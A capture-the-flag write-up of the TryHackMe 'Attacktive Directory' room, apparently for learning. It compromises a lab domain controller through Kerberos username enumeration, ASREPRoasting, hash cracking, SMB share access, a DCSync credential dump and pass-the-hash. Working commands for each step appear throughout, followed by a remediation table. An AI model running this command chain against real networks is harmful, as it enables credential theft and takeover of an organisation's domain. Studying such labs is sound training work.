# TryHackMe — Attacktive Directory

**Platform:** TryHackMe
**Difficulty:** Easy / Medium
**OS:** Windows (Active Directory / Domain Controller)
**Target IP:** 10.10.95.2 *(THM-assigned, changes per deployment)*
**Domain:** `spookysec.local`
**Skills:** Kerberos username enumeration (Kerbrute), ASREPRoasting, offline hash cracking, SMB share enumeration, Base64-encoded credential disclosure, DCSync attack, pass-the-hash

> This writeup redacts credentials and flag-equivalent values, keeping the method visible without handing over the room's answers directly.

## Summary

Attacktive Directory is a well-known Active Directory fundamentals room built around `spookysec.local`. Valid domain usernames are enumerated with Kerbrute, one of which has Kerberos pre-authentication disabled, enabling ASREPRoasting and yielding a crackable password hash. The recovered account can read an SMB share containing a Base64-encoded backup credential for a second, more privileged service account. That account has DCSync rights, allowing a full dump of every domain credential — including the Administrator's NTLM hash, which is used directly (pass-the-hash) for final access.

## Setup

BloodHound and its Neo4j graph database backend were installed locally in preparation for attack-path analysis:

```bash
sudo apt install openjdk-11-jdk neo4j bloodhound
# Default Neo4j credentials: neo4j / password (changed on first login)
```

## Enumeration

### Nmap

The scan identified a Windows Domain Controller, with the LDAP/SMB banners revealing the domain name:

```
Domain: spookysec.local
Hostname: AttacktiveDirectory.spookysec.local
```

### Kerberos Username Enumeration (Kerbrute)

Using the room-provided username wordlist, **Kerbrute** was used to validate which usernames actually exist in the domain, by abusing the fact that Kerberos pre-authentication responses differ for valid vs. invalid usernames:

```bash
kerbrute userenum --dc 10.10.95.2 -d spookysec.local userlist.txt
```

This confirmed a list of valid domain usernames, two of which stood out as worth prioritizing:

```
svc-admin
backup
```

## Initial Access

### ASREPRoasting

The confirmed username list was tested for **ASREPRoasting** eligibility — accounts with Kerberos pre-authentication disabled can have their AS-REP response captured and cracked offline without needing any valid password first:

```bash
GetNPUsers.py spookysec.local/ -usersfile users.txt -outputfile asrep.out -format hashcat -no-pass -dc-ip 10.10.95.2
```

The `svc-admin` account returned a crackable hash. It was cracked offline with Hashcat:

```bash
hashcat -m 18200 asrep.out /usr/share/wordlists/rockyou.txt
```

This recovered valid credentials:

```
svc-admin : [REDACTED]
```

### SMB Share Enumeration

With valid domain credentials, SMB shares were enumerated:

```bash
smbclient -L //10.10.95.2 -U svc-admin
```

A **`backup`** share was found and accessed:

```bash
smbclient //spookysec.local/backup -U svc-admin
```

Inside, a file named `backup_credentials` contained a Base64-encoded string. Decoding it revealed a second set of domain credentials:

```bash
echo "<base64-string>" | base64 -d
```

```
backup@spookysec.local : [REDACTED]
```

## Privilege Escalation

### DCSync Attack

The `backup` account (a built-in-style account commonly granted replication rights in AD environments, as this room is designed to demonstrate) was tested for **DCSync** privileges — the ability to request directory replication data directly from the Domain Controller, as if the requesting account were itself a DC:

```bash
impacket-secretsdump -just-dc backup:'[REDACTED]'@spookysec.local
```

This succeeded, dumping NTLM hashes for every account in the domain, including:

```
Administrator : [NTLM hash redacted]
```

### Exploitation — Pass-the-Hash

Rather than attempting to crack the Administrator's NTLM hash, it was used directly for authentication (pass-the-hash) via Evil-WinRM, which supports NTLM hash-based login without needing the plaintext password:

```bash
evil-winrm -i 10.10.95.2 -u Administrator -H <ntlm-hash>
```

This provided full administrative access to the Domain Controller, and the room's flags were retrieved from the resulting session.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Kerberos username enumeration | Kerberos pre-authentication responses differ for valid vs. invalid usernames, leaking which accounts exist | Monitor for high-volume pre-authentication failure patterns (a hallmark of tools like Kerbrute); limit information leaked by AS-REQ responses where possible |
| ASREPRoasting | `svc-admin` had Kerberos pre-authentication disabled | Enable pre-authentication for all accounts unless a specific, well-understood reason exists not to |
| Weak service account password | `svc-admin`'s password was present in common wordlists | Enforce strong, randomly generated passwords for service accounts |
| Credentials stored Base64-encoded on an SMB share | A "backup" credential was stored Base64-encoded — not encrypted — on an accessible share | Base64 is encoding, not encryption, and provides zero confidentiality; never store credentials this way. Use a secrets manager, and restrict share ACLs to only the accounts that need them |
| Overly privileged `backup` account (DCSync rights) | A non-administrative-sounding account held full directory replication rights | Apply least privilege; only Domain Controllers and explicitly authorized accounts (e.g. for legitimate backup/replication tooling) should hold `DS-Replication-Get-Changes*` rights, and these should be audited regularly |
| Pass-the-hash viable for Administrator | No mitigations (e.g. Credential Guard, restricted admin mode) prevented NTLM hash reuse for authentication | Enable Credential Guard; restrict NTLM authentication where feasible in favor of Kerberos; monitor for anomalous NTLM authentication from unexpected hosts |

## Tools Used

- Neo4j / BloodHound — attack path analysis tooling (setup)
- `nmap` — port/service and domain discovery
- Kerbrute — Kerberos username enumeration
- Impacket (`GetNPUsers.py`, `secretsdump.py`) — ASREPRoasting and DCSync
- Hashcat — offline hash cracking
- `smbclient` — SMB share enumeration
- `base64` — decoding the stored backup credential
- `evil-winrm` — pass-the-hash authentication and remote access
